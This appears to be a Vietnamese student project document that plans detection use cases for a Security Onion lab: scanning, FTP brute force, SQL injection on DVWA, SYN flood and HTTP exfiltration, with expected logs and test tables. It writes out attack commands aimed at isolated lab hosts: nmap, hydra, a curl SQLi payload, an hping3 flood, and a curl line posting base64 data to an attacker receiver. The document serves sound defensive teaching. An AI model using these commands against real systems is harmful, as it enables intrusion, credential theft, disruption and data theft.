- **Alert khác event/log thế nào?** Alert = phán xét theo rule (có thể sai); event/log = ghi nhận sự kiện quan sát được (vẫn phụ thuộc sensor thấy được traffic).
- **Analyst dựa vào đâu để kết luận?** Tương quan nhiều nguồn khớp nhau về IP/port/thời gian/nội dung. **Lưu ý:** Suricata alert + Zeek conn.log + PCAP đến từ **cùng một sensor** nên **không độc lập** với nhau; muốn xác nhận độc lập, đối chiếu thêm **host/application log** (Elastic Agent). Tương quan trong cùng sensor vẫn hữu ích để loại FP, nhưng không đồng nghĩa "nhiều nguồn độc lập".

---

## 10. Phân tích chi tiết 7 use case

> **Nguyên tắc chung cho mọi use case:**
> - Chỉ thực hiện trong VMnet10 cô lập, giữa các VM có địa chỉ đã định.
> - Mục tiêu đồ án là **phát hiện & điều tra**, không phải khai thác. Các lệnh minh họa giữ ở mức tối thiểu cần để sinh traffic đặc trưng cho mục đích phát hiện; không nhằm tối ưu cho tấn công thực tế.
> - Sau mỗi use case: thu bằng chứng → khôi phục snapshot.
> - Trước mỗi use case: đã qua test visibility (mục 7.3).

> **Ba cặp khái niệm phải phân biệt rõ trong mọi UC (giảng viên hay vặn):**
> - **Simulation vs Real attack:** mọi UC ở đây là **mô phỏng trong lab cô lập**, một nguồn, dữ liệu giả lập — không phải tấn công thật trên hệ thống production.
> - **Attack attempt vs success:** *attempt* = có hành vi/traffic tấn công (ví dụ gửi payload SQLi, thử credential); *success* = đạt mục tiêu (lấy được dữ liệu DBMS, đăng nhập đúng). NSM thường thấy *attempt* dễ hơn *success*; muốn khẳng định *success* cần bằng chứng kết quả (response lỗi DBMS, mã 230 FTP, dữ liệu trả về) — không suy ra từ việc chỉ thấy payload.
> - **DoS vs DDoS:** *DoS* = một nguồn; *DDoS* = **nhiều nguồn phân tán**. UC05 là **DoS/flood một nguồn**, **không** phải DDoS — gọi đúng tên trong báo cáo.

Mỗi use case gồm: **A. Thông tin chung · B. Cơ sở lý thuyết · C. Kịch bản thực nghiệm · D. Cơ chế phát hiện · E. Bằng chứng cần thu thập · F. Kết quả mong đợi · G. Bảng Test Case · H. Câu hỏi phản biện.**

---

### UC01 — Port Scanning / Reconnaissance

#### A. Thông tin chung
- **Mã:** UC01 · **Tên:** Trinh sát & quét cổng
- **Nhóm hành vi:** Reconnaissance (MITRE ATT&CK T1046 — Network Service Discovery) `CẦN XÁC MINH`
- **Mục tiêu kiểm thử:** Chứng minh SO phát hiện hành vi quét cổng và cung cấp đủ ngữ cảnh.
- **Ưu tiên:** Cao (nền tảng, thường là bước đầu chuỗi tấn công).
- **Thành phần SO liên quan:** Suricata, Zeek (conn.log), PCAP.
- **Nguồn/đích:** ATK 10.10.10.10 → MS2 10.10.10.30 (và/hoặc VIC 10.10.10.20).

#### B. Cơ sở lý thuyết
Quét cổng là việc gửi gói thăm dò tới nhiều cổng để lập bản đồ dịch vụ mở. Dấu hiệu mạng: **một nguồn kết nối tới nhiều cổng/nhiều đích trong thời gian ngắn**, nhiều SYN không hoàn tất bắt tay, tỷ lệ "connection attempt" cao bất thường. Phát hiện sớm reconnaissance giúp chặn chuỗi tấn công từ gốc.

#### C. Kịch bản thực nghiệm
- **Tiên quyết:** MS2 chạy, có cổng mở (21/FTP, 80/HTTP, …); visibility OK.
- **Công cụ:** `nmap` (chuẩn công nghiệp, log rõ ràng, dễ tái lập).
- **Quy trình:** ATK quét cổng MS2; quan sát trên SO.

```bash
# ATK → MS2, quét cổng cơ bản trong lab cô lập
nmap -sS -p 1-1024 10.10.10.30
```

- **Dừng/khôi phục:** kết thúc quét; snapshot ATK/MS2 về baseline.

#### D. Cơ chế phát hiện
- **Suricata:** **không giả định** ET OPEN chắc chắn có rule bắn cho mẫu scan này — nhiều loại scan (nhất là SYN/connect scan tốc độ vừa) **có thể không khớp** signature nào. Nếu cần cảnh báo chắc chắn, phải dựa **custom rule** (threshold theo số cổng/đích) hoặc dựa phân tích Zeek. Mọi sid ET OPEN nêu ra phải `CẦN XÁC MINH` là có thật và có bắn.
- **Zeek conn.log (nguồn phát hiện chính của UC này):** nhiều dòng từ cùng `id.orig_h` tới nhiều `id.resp_p`, `conn_state` nhiều giá trị S0/REJ (SYN không phản hồi/bị từ chối). Đây là bằng chứng không phụ thuộc việc có rule Suricata hay không.
- **Hiển thị:** SOC Alerts + Hunt (lọc theo source IP).
- **Rule tùy chỉnh (nếu cần):** đếm số cổng đích distinct trên một nguồn trong cửa sổ thời gian (threshold). Logic: `source=ATK`, `count(distinct dest_port) > N` trong `T giây`.
- **Giới hạn:** quét chậm (slow scan) có thể lọt ngưỡng → nêu rõ.

#### E. Bằng chứng cần thu thập
Alert (nếu có) · conn.log các dòng S0/REJ · PCAP đoạn SYN · source/dest IP · dải dest port · timestamp · ảnh SOC Hunt.

#### F. Kết quả mong đợi
- **Pass:** SO ghi nhận mẫu "một nguồn → nhiều cổng/đích"; analyst truy ra ATK là nguồn.
- **Fail:** không thấy dòng conn.log tương ứng → nghi vấn visibility (quay lại mục 7).
- **FP/FN:** FP khi có tool quản trị quét hợp lệ; FN khi slow scan.

#### G. Bảng Test Case

| Test ID | Điều kiện | Hành động | Kết quả mong đợi | Bằng chứng | Pass/Fail |
|---|---|---|---|---|---|
| UC01-T1 | Visibility OK | nmap -sS 1-1024 → MS2 | **conn.log**: một `id.orig_h` tới nhiều `id.resp_p`, nhiều S0/REJ | conn.log, PCAP | `CẦN KIỂM THỬ` |
| UC01-T1b (alert — có điều kiện) | **Đã xác minh** có rule scan bắn | nmap như trên | Suricata alert scan xuất hiện | alert | `CẦN XÁC MINH` rule trước |
| UC01-T2 (đối chứng) | Không quét | Truy cập FTP hợp lệ 1 lần | Không mẫu scan trong conn.log | conn.log 1 dòng | `CẦN KIỂM THỬ` |

> **Phân biệt Pass:** **Pass** = thu được bằng chứng hành vi (conn.log cho thấy mẫu scan) — đây là tiêu chí chính, **không phụ thuộc** Suricata. **Pass (Suricata alert)** = chỉ áp dụng ở UC01-T1b khi rule tương ứng **đã được xác minh** là tồn tại và bắn; nếu chưa xác minh rule, **không** coi "thiếu alert" là Fail.

#### H. Câu hỏi phản biện
1. *Phân biệt quét cổng với traffic quản trị bình thường thế nào?* → Dựa trên số cổng/đích distinct trong cửa sổ thời gian + conn_state S0/REJ, không chỉ một kết nối.
2. *Nếu attacker quét chậm (1 cổng/phút) thì sao?* → Có thể lọt threshold; cần hạ ngưỡng hoặc dựa Zeek long-window analysis; nêu là giới hạn.
3. *Tại sao conn.log quan trọng hơn chỉ alert?* → Alert có thể FP/FN; conn.log cho bức tranh đầy đủ để xác nhận.

---

### UC02 — Brute-force FTP

#### A. Thông tin chung
- **Mã:** UC02 · **Tên:** Dò mật khẩu FTP
- **Nhóm hành vi:** Credential Access — Brute Force (T1110) `CẦN XÁC MINH`
- **Mục tiêu:** Phát hiện chuỗi đăng nhập thất bại liên tiếp tới cổng 21.
- **Ưu tiên:** Cao.
- **Thành phần SO:** Suricata, Zeek (ftp.log, conn.log), PCAP.
- **Nguồn/đích:** ATK 10.10.10.10 → **MS2 10.10.10.30:21** (phát hiện thuần NSM).
  > **Đồng bộ với Đồ án 2:** Đồ án 1 chỉ *phát hiện* nên dùng FTP có sẵn trên MS2. Đồ án 2 có bước *phản ứng* (endpoint containment) cần victim có NIC quản trị, mà MS2 không có → Đồ án 2 chạy biến thể UC02 với **FTP đặt trên VIC 10.10.10.20:21**. Cùng một UC, khác target vì **lý do kỹ thuật: điểm thực thi phản ứng**. Dấu hiệu/log source giống nhau (ftp.log 530).

#### B. Cơ sở lý thuyết
Brute-force thử nhiều cặp user/pass đến khi đúng. Dấu hiệu mạng: **nhiều phiên FTP ngắn tới cổng 21, nhiều phản hồi `530 Login incorrect`, tần suất cao từ một nguồn**. FTP truyền cleartext nên command/response quan sát được trực tiếp.

#### C. Kịch bản thực nghiệm
- **Tiên quyết:** MS2 chạy dịch vụ FTP (port 21 mở).
- **Công cụ:** `hydra` (phổ biến, tái lập được) với một **danh sách nhỏ** trong lab.
- **Quy trình:** ATK chạy thử một danh sách ngắn user/pass tới FTP của MS2.

```bash
# ATK → MS2, trong lab cô lập; wordlist nhỏ chỉ để sinh mẫu brute-force
hydra -L users.txt -P pass.txt ftp://10.10.10.30
```

- **Dừng/khôi phục:** dừng hydra; snapshot.

#### D. Cơ chế phát hiện
- **Suricata:** **không giả định** ET OPEN chắc chắn có rule brute-force FTP phù hợp; nếu có thì thường theo ngưỡng số lần thất bại. Phải `CẦN XÁC MINH` rule tồn tại và bắn trong lab; nếu không, dùng **custom rule** đếm `530`.
- **Zeek ftp.log (nguồn phát hiện chính):** chuỗi `command=USER/PASS`, `reply_code=530` lặp lại; conn.log nhiều phiên ngắn cùng nguồn→đích:21. Bằng chứng này độc lập với việc có rule Suricata.
- **Rule tùy chỉnh:** đếm `530` phản hồi từ MS2 tới một nguồn > N trong T giây.
- **Giới hạn:** nếu attacker giảm tốc độ hoặc dùng nhiều nguồn, ngưỡng đơn giản có thể trượt.

#### E. Bằng chứng
alert brute-force · ftp.log (530 lặp) · conn.log nhiều phiên:21 · PCAP có USER/PASS cleartext · source IP · timestamp chuỗi · ảnh SOC.

#### F. Kết quả mong đợi
- **Pass (bằng chứng chính):** `ftp.log` cho thấy chuỗi `reply_code=530` lặp bất thường từ một nguồn (+ conn.log nhiều phiên:21); truy ra ATK. **Không phụ thuộc** Suricata.
- **Pass (Suricata alert) — có điều kiện:** chỉ khi rule brute-force FTP (ET hoặc custom) **đã được xác minh** bắn.
- **Fail:** không có ftp.log dù có traffic FTP → kiểm tra Zeek parse FTP / visibility. **Thiếu alert mà rule chưa xác minh KHÔNG phải Fail.**
- **FP/FN:** FP khi người dùng gõ sai pass vài lần; FN khi tốc độ rất chậm.

#### G. Bảng Test Case

| Test ID | Điều kiện | Hành động | Kết quả mong đợi | Bằng chứng | Pass/Fail |
|---|---|---|---|---|---|
| UC02-T1 | FTP mở, visibility OK | hydra danh sách nhỏ | **ftp.log**: nhiều `530`; conn.log nhiều phiên:21 | ftp.log, conn.log, PCAP | `CẦN KIỂM THỬ` |
| UC02-T1b (alert — có điều kiện) | **Đã xác minh** rule brute-force bắn | hydra như trên | Suricata alert brute-force | alert | `CẦN XÁC MINH` rule trước |
| UC02-T2 (đối chứng) | Đăng nhập đúng 1 lần | 1 USER/PASS hợp lệ | ftp.log 1 phiên `230`, không chuỗi 530 | ftp.log | `CẦN KIỂM THỬ` |

#### H. Câu hỏi phản biện
1. *Chứng minh là brute-force chứ không phải user quên mật khẩu?* → Tần suất + số lần 530 + nhiều cặp credential khác nhau trong thời gian ngắn.
2. *Nếu FTP dùng TLS (FTPS) thì còn thấy 530 không?* → Không thấy nội dung command; chuyển sang dựa metadata conn.log (số phiên, nhịp độ) → giới hạn phát hiện.
3. *Rule của bạn có gây FP với backup tự động login không?* → Có thể; cần whitelist nguồn hợp lệ.

---

### UC03 — FTP File Access and Transfer Monitoring

#### A. Thông tin chung
- **Mã:** UC03 · **Tên:** Giám sát truy cập & truyền file qua FTP
- **Nhóm hành vi:** Collection/Transfer — giám sát hành vi dùng dịch vụ FTP (không phải khai thác lỗ hổng).
- **Mục tiêu:** Sau khi (giả định) có credential hợp lệ, quan sát hành vi truy cập/di chuyển file qua FTP và khả năng SO ghi nhận bằng metadata.
- **Ưu tiên:** Trung bình.
- **Thành phần SO:** Zeek (ftp.log, files.log), PCAP, Suricata.
- **Nguồn/đích:** ATK → MS2:21.

> **Đổi tên & phạm vi (tiếp thu):** Use case này **không khai thác lỗ hổng FTP**; nó chỉ **giám sát** hành vi truy cập/truyền file trên một phiên FTP đã xác thực. Vì vậy đặt đúng tên là *FTP File Access and Transfer Monitoring*, tránh gọi là "exploitation".

#### B. Cơ sở lý thuyết
FTP cleartext cho phép quan sát lệnh (`RETR`, `STOR`, `LIST`) và tên file. Trọng tâm: **NSM ghi lại hành vi truyền file qua metadata**, phục vụ phát hiện truy cập/di chuyển dữ liệu bất thường — không liên quan đến việc khai thác lỗ hổng phần mềm FTP.

#### C. Kịch bản thực nghiệm
- **Tiên quyết:** có credential hợp lệ (từ UC02 hoặc tài khoản test).
- **Công cụ:** FTP client chuẩn.
- **Quy trình:** ATK đăng nhập FTP MS2, liệt kê và tải một file test.

```bash
# ATK → MS2, dùng credential test trong lab
ftp 10.10.10.30
# ls ; get <tên_file_test>
```

- **Dừng/khôi phục:** đóng phiên; snapshot.

#### D. Cơ chế phát hiện
- **Zeek ftp.log:** `command=RETR/STOR`, `arg=<file>`, `reply_code=226` (transfer complete).
- **Zeek files.log:** metadata file truyền qua FTP (kích thước, loại).
- **Suricata:** có thể alert nếu file/khớp signature; thường đây là ca **Zeek-centric**.
- **Giới hạn:** nếu dùng SFTP/FTPS (mã hóa) → không thấy tên file/command.

#### E. Bằng chứng
ftp.log (RETR/STOR + tên file) · files.log · conn.log · PCAP phiên truyền · timestamp · ảnh SOC Hunt.

#### F. Kết quả mong đợi
- **Pass:** ghi nhận lệnh truyền file + tên file qua ftp.log.
- **Fail:** không có ftp.log dù có truyền → kiểm tra Zeek parse/visibility.
- **FP/FN:** FP thấp (hành vi rõ ràng); FN khi mã hóa.

#### G. Bảng Test Case

| Test ID | Điều kiện | Hành động | Kết quả mong đợi | Bằng chứng | Pass/Fail |
|---|---|---|---|---|---|
| UC03-T1 | Có credential, visibility OK | RETR 1 file test | ftp.log RETR + files.log | ftp.log, files.log, PCAP | `CẦN KIỂM THỬ` |
| UC03-T2 (đối chứng) | Chỉ đăng nhập, không truyền | LIST | ftp.log LIST, không files.log | ftp.log | `CẦN KIỂM THỬ` |

#### H. Câu hỏi phản biện
1. *NSM phân biệt truyền file hợp lệ và trái phép thế nào?* → NSM ghi *hành vi*; "trái phép" là kết luận cần ngữ cảnh (giờ giấc, tài khoản, hướng truyền) — không tự suy ra từ gói tin.
2. *Nếu FTP passive mode với cổng dữ liệu động thì theo dõi ra sao?* → Zeek theo được phiên data qua ftp.log/conn.log liên kết; nêu nếu có khó khăn.
3. *Vì sao dùng Zeek hơn Suricata ở đây?* → Hành vi không nhất thiết khớp signature; cần metadata giao dịch.

---

### UC04 — SQL Injection (DVWA)

#### A. Thông tin chung
- **Mã:** UC04 · **Tên:** Chèn mã SQL vào ứng dụng web
- **Nhóm hành vi:** Initial Access / Web Exploitation — (liên quan OWASP A03 Injection).
- **Mục tiêu:** Phát hiện payload SQLi trong HTTP request và dấu hiệu lỗi DBMS trong response.
- **Ưu tiên:** Cao.
- **Thành phần SO:** Suricata (HTTP), Zeek (http.log), PCAP.
- **Nguồn/đích:** ATK 10.10.10.10 → **VIC 10.10.10.20 chạy DVWA** (HTTP 80). *(DVWA đặt trên VIC để thống nhất; lệnh ở mục C dùng 10.10.10.20.)*

#### B. Cơ sở lý thuyết
SQLi chèn cú pháp SQL vào tham số đầu vào để thay đổi truy vấn. Dấu hiệu mạng (khi HTTP không mã hóa): **URI/body chứa chuỗi đặc trưng** (toán tử SQL, `UNION SELECT`, comment `-- -`), và **response chứa thông báo lỗi DBMS**. Phát hiện ở tầng mạng phụ thuộc việc traffic là HTTP cleartext.

#### C. Kịch bản thực nghiệm
- **Tiên quyết:** DVWA chạy, security level thấp (môi trường học), visibility OK.
- **Công cụ:** trình duyệt hoặc `curl` để gửi tham số test.
- **Quy trình:** ATK gửi một request có tham số SQLi mẫu tới DVWA; quan sát http.log/alert.

```bash
# ATK → DVWA: request mang payload SQLi THỬ NGHIỆM để sinh mẫu trong HTTP (lab học tập)
# LƯU Ý số cột: UNION SELECT phải khớp SỐ CỘT của truy vấn gốc, nếu không sẽ lỗi (không "thành công").
# DVWA SQLi (security=low) truy vấn 2 cột (first_name, last_name) → dùng 2 NULL:
curl "http://10.10.10.20/vulnerabilities/sqli/?id=1'+UNION+SELECT+NULL,NULL--+-&Submit=Submit"
```

> **`[NEED CONFIRMATION]`: số cột đúng phụ thuộc phiên bản/cấu hình DVWA thực tế.** Không mặc định `UNION SELECT NULL` (1 cột) là phù hợp. Trước khi demo khai thác, xác định số cột (ví dụ thử `ORDER BY n` tăng dần đến khi lỗi). **Dù số cột sai, mục tiêu NSM vẫn đạt**: Suricata/Zeek vẫn *thấy* chuỗi payload trong HTTP — phát hiện **không** đòi hỏi khai thác thành công.

- **Dừng/khôi phục:** snapshot VIC/DVWA (DB có thể thay đổi).

#### D. Cơ chế phát hiện
- **Suricata:** rule họ `WEB_SERVER`/`SQL_INJECTION` trong ET OPEN khớp chuỗi đặc trưng trong HTTP URI/body. `CẦN XÁC MINH` sid.
- **Zeek http.log:** `method`, `uri` (chứa payload), `status_code`, `host`, `user_agent`.
- **Rule tùy chỉnh:** so khớp chuỗi `union select`/`-- -` trong `http.uri` (lưu ý tránh FP với nội dung hợp lệ). Logic: content-match không phân biệt hoa thường trong URI.
- **Giới hạn:** nếu HTTPS → không thấy URI/body; nếu payload mã hóa/obfuscate → có thể trượt signature.

#### E. Bằng chứng
alert SQLi · http.log (uri payload, status) · PCAP request+response (lỗi DBMS) · source IP · timestamp · ảnh SOC · (tùy) nội dung response giải mã bằng CyberChef.

#### F. Kết quả mong đợi — phân biệt ba mức
- **SQLi attempt (Pass chính):** `http.log` ghi URI chứa payload SQLi → chứng minh **có hành vi thử**. Đây là mục tiêu NSM, đạt được **bất kể** khai thác có thành công hay không.
- **SQLi được phát hiện:** Suricata bắn alert SQLi — **chỉ khi** rule tương ứng đã xác minh (`CẦN XÁC MINH`).
- **SQLi khai thác thành công:** chỉ kết luận khi có **bằng chứng kết quả** trong response (dữ liệu DBMS trả về / lỗi DBMS đúng cú pháp) — xem PCAP/CyberChef. **Không** suy ra "thành công" chỉ từ việc thấy payload.
- **Fail:** không thấy http.log dù có request → kiểm tra visibility/Zeek HTTP.
- **FP/FN:** FP khi từ khóa SQL xuất hiện hợp lệ (search box); FN khi HTTPS/obfuscation.

#### G. Bảng Test Case

| Test ID | Điều kiện | Hành động | Kết quả mong đợi | Bằng chứng | Pass/Fail |
|---|---|---|---|---|---|
| UC04-T1 | DVWA HTTP, visibility OK | Gửi 1 request SQLi mẫu | http.log có payload + alert | http.log, alert, PCAP | `CẦN KIỂM THỬ` |
| UC04-T2 (đối chứng) | Request bình thường | id=1 hợp lệ | Không alert SQLi | http.log status 200 | `CẦN KIỂM THỬ` |

#### H. Câu hỏi phản biện
1. *Nếu ứng dụng chạy HTTPS thì hệ thống còn phát hiện SQLi không?* → Không thấy nội dung; phải dựa TLS metadata + host log/WAF → giới hạn rõ ràng của NSM thuần.
2. *Làm sao giảm FP khi "select" xuất hiện trong truy vấn hợp lệ?* → Kết hợp nhiều token (`union`+`select`+comment), giới hạn field, điều chỉnh ngưỡng.
3. *Alert Suricata đủ để kết luận tấn công thành công chưa?* → Chưa; cần response lỗi DBMS/ dữ liệu trả về (PCAP) để phân biệt "thử" và "thành công".

---

### UC05 — DoS / Flood simulation (một nguồn)

#### A. Thông tin chung
- **Mã:** UC05 · **Tên:** Mô phỏng DoS/flood một nguồn (SYN flood tới cổng dịch vụ)
- **Nhóm hành vi:** Impact — Network DoS (T1498/T1499) `CẦN XÁC MINH`
- **Mục tiêu:** Phát hiện mẫu lưu lượng flood và **phân biệt rõ** với DDoS thật.
- **Ưu tiên:** Cao (giảng viên hay vặn khái niệm).
- **Thành phần SO:** Suricata (custom rule), Zeek (conn.log), PCAP.
- **Nguồn/đích:** ATK 10.10.10.10 → **MS2 10.10.10.30:21** (phát hiện thuần NSM).
  > **Đồng bộ với Đồ án 2:** như UC02 — Đồ án 2 chạy biến thể phản ứng với victim **VIC 10.10.10.20** (cần NIC quản trị để containment). Dấu hiệu (SYN flood, conn_state S0) và log source (conn.log) giống nhau; chỉ khác target vì điểm thực thi phản ứng.

#### B. Cơ sở lý thuyết
DoS làm cạn tài nguyên để dịch vụ gián đoạn. SYN flood gửi nhiều SYN không hoàn tất bắt tay. Dấu hiệu: **tỷ lệ SYN rất cao, ít/không có SYN-ACK hoàn tất, conn_state S0 tăng vọt từ một nguồn**.

> **Tuyên bố giới hạn bắt buộc:** Đây là **DoS/flood simulation từ một nguồn**. Nó **không** chứng minh một **DDoS phân tán** (nhiều nguồn, botnet). Mọi kết luận chỉ nói về mẫu flood một nguồn trong lab.

#### C. Kịch bản thực nghiệm
- **Tiên quyết:** đã tạo rule phát hiện trước (Detection), visibility OK.
- **Công cụ:** `hping3` tạo SYN flood **có kiểm soát, thời gian ngắn** trong lab cô lập.
- **Quy trình:** tạo custom rule → chạy flow flood ngắn → quan sát.

```bash
# ATK → MS2, flood SYN CÓ GIỚI HẠN THỜI GIAN (5 giây) trong lab cô lập để sinh mẫu DoS
# `timeout 5s` tự kết thúc hping3 sau 5 giây — không phụ thuộc thao tác tay, tránh flood kéo dài
timeout 5s sudo hping3 -S -p 21 --flood 10.10.10.30
```

> **Cảnh báo an toàn (bắt buộc):**
> - Chỉ chạy trong **lab cô lập VMnet10** (no gateway); **không bao giờ** nhắm địa chỉ ngoài lab.
> - `--flood` phát gói tối đa tốc độ → **theo dõi CPU/RAM của MS2 và của ATK** trong khi chạy; nếu VM gần treo, giảm thời gian (ví dụ `timeout 2s`).
> - Snapshot MS2 **trước** khi chạy để khôi phục nhanh nếu dịch vụ treo.

- **Dừng/khôi phục:** `timeout` tự dừng sau 5 giây (hoặc Ctrl+C nếu cần); khôi phục snapshot MS2.

#### D. Cơ chế phát hiện
- **Rule tùy chỉnh (trọng tâm):** đếm số SYN tới một đích/cổng vượt ngưỡng trong cửa sổ thời gian (threshold/detection_filter). Logic: `flags:S`, `track by_src`/`by_dst`, `count N`, `seconds T`.
- **Zeek conn.log:** bùng nổ dòng `conn_state=S0`, cùng `id.orig_h`, `id.resp_p=21`.
- **Suricata flow/stats:** tốc độ gói bất thường.
- **Giới hạn:** ngưỡng cố định dễ FP khi test tải hợp lệ; flood rất ngắn có thể dưới ngưỡng.

#### E. Bằng chứng
custom alert (sid tự định nghĩa) · conn.log S0 hàng loạt · PCAP mẫu SYN · tần suất gói · source IP đơn · timestamp · ảnh SOC Dashboards (đỉnh lưu lượng).

#### F. Kết quả mong đợi
- **Pass:** custom rule bắn alert khi vượt ngưỡng; conn.log cho thấy flood một nguồn.
- **Fail:** không alert dù flood → kiểm tra rule/threshold/visibility.
- **FP/FN:** FP khi stress-test hợp lệ; FN khi dưới ngưỡng.

#### G. Bảng Test Case

| Test ID | Điều kiện | Hành động | Kết quả mong đợi | Bằng chứng | Pass/Fail |
|---|---|---|---|---|---|
| UC05-T1 | Có custom rule, visibility OK | hping3 SYN flood ngắn | Alert custom + S0 tăng vọt | alert, conn.log, PCAP, dashboard | `CẦN KIỂM THỬ` |
| UC05-T2 (đối chứng) | Lưu lượng bình thường | vài kết nối hợp lệ | Không vượt ngưỡng | conn.log bình thường | `CẦN KIỂM THỬ` |

#### H. Câu hỏi phản biện
1. *Nếu chỉ có một nguồn phát traffic thì có gọi là DDoS không?* → **Không.** Chỉ là DoS/flood một nguồn; DDoS cần nhiều nguồn phân tán. Báo cáo phải gọi đúng tên.
2. *Ngưỡng rule chọn thế nào để không FP?* → Dựa baseline lưu lượng bình thường của lab; nêu cách chọn N/T và rủi ro.
3. *IP nguồn giả mạo (spoof) thì truy vết ra sao?* → Trong lab 1 nguồn thật; nếu spoof, NSM thấy SYN nhưng IP nguồn không tin cậy → giới hạn truy vết, cần cơ chế khác.

---

### UC06 — HTTP Data Exfiltration

#### A. Thông tin chung
- **Mã:** UC06 · **Tên:** Rò rỉ dữ liệu ra ngoài qua HTTP
- **Nhóm hành vi:** Exfiltration. Ánh xạ đúng là **T1048 — Exfiltration Over Alternative Protocol** (cụ thể **T1048.003 — Over Unencrypted Non-C2 Protocol** vì dùng HTTP thường tới web server attacker), **không phải T1041** (T1041 là *Exfiltration Over C2 Channel* — kịch bản này **không** có kênh C2). `CẦN XÁC MINH` ánh xạ.
- **Mục tiêu:** Phát hiện client gửi dữ liệu (mã hóa/encode) tới đích lạ qua HTTP.
- **Ưu tiên:** Cao.
- **Thành phần SO:** Zeek (http.log, conn.log, files.log), Suricata, PCAP, CyberChef.
- **Nguồn/đích:** VIC 10.10.10.20 (giả định đã bị chiếm) → ATK 10.10.10.10 (đóng vai điểm nhận ngoài vùng giám sát mô phỏng).

#### B. Cơ sở lý thuyết
Exfiltration là chuyển dữ liệu nội bộ ra ngoài. Qua HTTP, dữ liệu thường được **encode (Base64)** để che nội dung và nhét vào body/URI. Dấu hiệu: **kết nối tới IP/đích bất thường, POST kích thước lớn bất thường, chuỗi Base64 dài trong body, hướng truyền outbound bất thường**.

#### C. Kịch bản thực nghiệm
- **Tiên quyết:** dựng một HTTP endpoint test trên ATK (vai điểm nhận); visibility OK.
- **Công cụ:** web server đơn giản (ví dụ Python `http.server`) + `curl` POST dữ liệu test đã encode.
- **Quy trình:** VIC gửi một POST chứa chuỗi Base64 (dữ liệu test, **không** dữ liệu thật) tới ATK.

> **Đính chính kỹ thuật (bug bản nháp):** `python3 -m http.server` dùng `SimpleHTTPRequestHandler` **chỉ xử lý GET/HEAD**, **không có `do_POST`** → một POST sẽ bị trả **501 Unsupported method** và server không nhận được body. Do đó điểm nhận phải là listener có `do_POST`. Dùng đoạn sau thay thế:

```python
# ATK (10.10.10.10): điểm nhận test CÓ do_POST — file exfil_sink.py
# Chạy: python3 -I exfil_sink.py   (cổng 8080, chỉ dùng trong lab cô lập)
from http.server import BaseHTTPRequestHandler, HTTPServer

class Sink(BaseHTTPRequestHandler):
    def do_POST(self):
        length = int(self.headers.get('Content-Length', 0))
        body = self.rfile.read(length)          # nhận dữ liệu test
        print(f"[sink] {self.path} len={length} body={body[:64]!r}")
        self.send_response(200); self.end_headers(); self.wfile.write(b"OK")

# Bind VÀO IP NIC lab của ATK, không phải 0.0.0.0 (tránh lắng nghe trên cả NIC quản trị)
HTTPServer(("10.10.10.10", 8080), Sink).serve_forever()
```

```bash
# VIC (10.10.10.20) → ATK: gửi dữ liệu test đã encode để sinh mẫu exfil (dữ liệu giả lập)
echo "lab-test-data-123" | base64 | curl -X POST --data-binary @- http://10.10.10.10:8080/upload
```

- **Dừng/khôi phục:** dừng `exfil_sink.py`; snapshot.

#### D. Cơ chế phát hiện
- **Zeek http.log:** `method=POST`, `host=10.10.10.10:8080`, `request_body_len` lớn, `uri=/upload`.
- **Zeek conn.log:** outbound tới IP không thuộc danh sách đích hợp lệ.
- **Suricata:** rule phát hiện chuỗi Base64 dài/POST tới đích lạ (có thể custom). `CẦN XÁC MINH`
- **CyberChef:** giải Base64 từ PCAP để xác nhận nội dung bị đưa ra.
- **Rule tùy chỉnh:** cảnh báo POST có body > ngưỡng tới đích ngoài whitelist; hoặc regex chuỗi Base64 dài.
- **Giới hạn:** HTTPS → không thấy body; dữ liệu chia nhỏ/giấu trong ảnh → khó. **Thêm:** nếu khối exfil > ~1 MB trong một flow, Suricata PCAP có thể **ngừng ghi phần vượt stream depth** → PCAP chỉ còn phần đầu; http.log vẫn ghi `request_body_len` nhưng nội dung đầy đủ có thể không có trong PCAP (xem mục 8.1).

#### E. Bằng chứng
http.log (POST, body_len, host) · conn.log outbound · PCAP có body Base64 · kết quả CyberChef giải mã · source/dest IP · timestamp · ảnh SOC.

#### F. Kết quả mong đợi
- **Attempt (dấu hiệu):** http.log có POST bất thường tới đích lạ → mới là **chỉ dấu**, chưa chứng minh exfil.
- **Pass (xác nhận):** ngoài POST, **giải mã được nội dung test từ PCAP** khớp dữ liệu nội bộ → mới kết luận exfil thành công. Một POST đơn thuần **không** chứng minh exfiltration.
- **Fail:** không có http.log POST → kiểm tra visibility/Zeek.
- **FP/FN:** FP khi upload hợp lệ (form); FN khi HTTPS/steganography.

#### G. Bảng Test Case

| Test ID | Điều kiện | Hành động | Kết quả mong đợi | Bằng chứng | Pass/Fail |
|---|---|---|---|---|---|
| UC06-T1 | Endpoint test, visibility OK | POST Base64 test | http.log POST + giải mã được | http.log, PCAP, CyberChef | `CẦN KIỂM THỬ` |
| UC06-T2 (đối chứng) | Duyệt web GET bình thường | GET trang nhỏ | Không cảnh báo exfil | http.log GET | `CẦN KIỂM THỬ` |

#### H. Câu hỏi phản biện
1. *Làm sao phân biệt exfil với upload hợp lệ?* → Đích (whitelist?), hướng, kích thước, nội dung encode, tần suất; không một yếu tố đơn lẻ.
2. *Nếu dùng HTTPS thì còn thấy Base64 không?* → Không thấy body; chỉ còn metadata (đích, kích thước, SNI) → giới hạn.
3. *CyberChef chứng minh điều gì mà http.log không?* → Nội dung thực sự bị đưa ra (giải mã), nâng từ "nghi ngờ" thành "xác nhận".

---

### UC07 — Malware delivery & C2 communication (mô phỏng)

#### A. Thông tin chung
- **Mã:** UC07 · **Tên:** Phát tán file độc & kênh C2 (mô phỏng đặc điểm quan sát được)
- **Nhóm hành vi:** Command and Control (T1071/T1105) `CẦN XÁC MINH`
- **Mục tiêu:** Phát hiện (a) tải file khả nghi qua HTTP, (b) kênh liên lạc ra ngoài có đặc điểm C2.
- **Ưu tiên:** Cao (khái niệm dễ bị lạm dụng → cần định nghĩa chặt).
- **Thành phần SO:** Zeek (http.log, files.log, conn.log, ssl.log), Suricata, Elastic Agent (host log VIC), PCAP.
- **Nguồn/đích:** VIC 10.10.10.20 ↔ ATK 10.10.10.10 (vai C2 server mô phỏng).

#### B. Cơ sở lý thuyết
C2 là kênh để kẻ tấn công điều khiển máy bị nhiễm. Đặc điểm quan sát được: **kết nối ra ngoài định kỳ (beaconing), tới đích cố định/bất thường, kích thước gói đều, đôi khi dùng HTTP/HTTPS/DNS làm vỏ bọc**. 

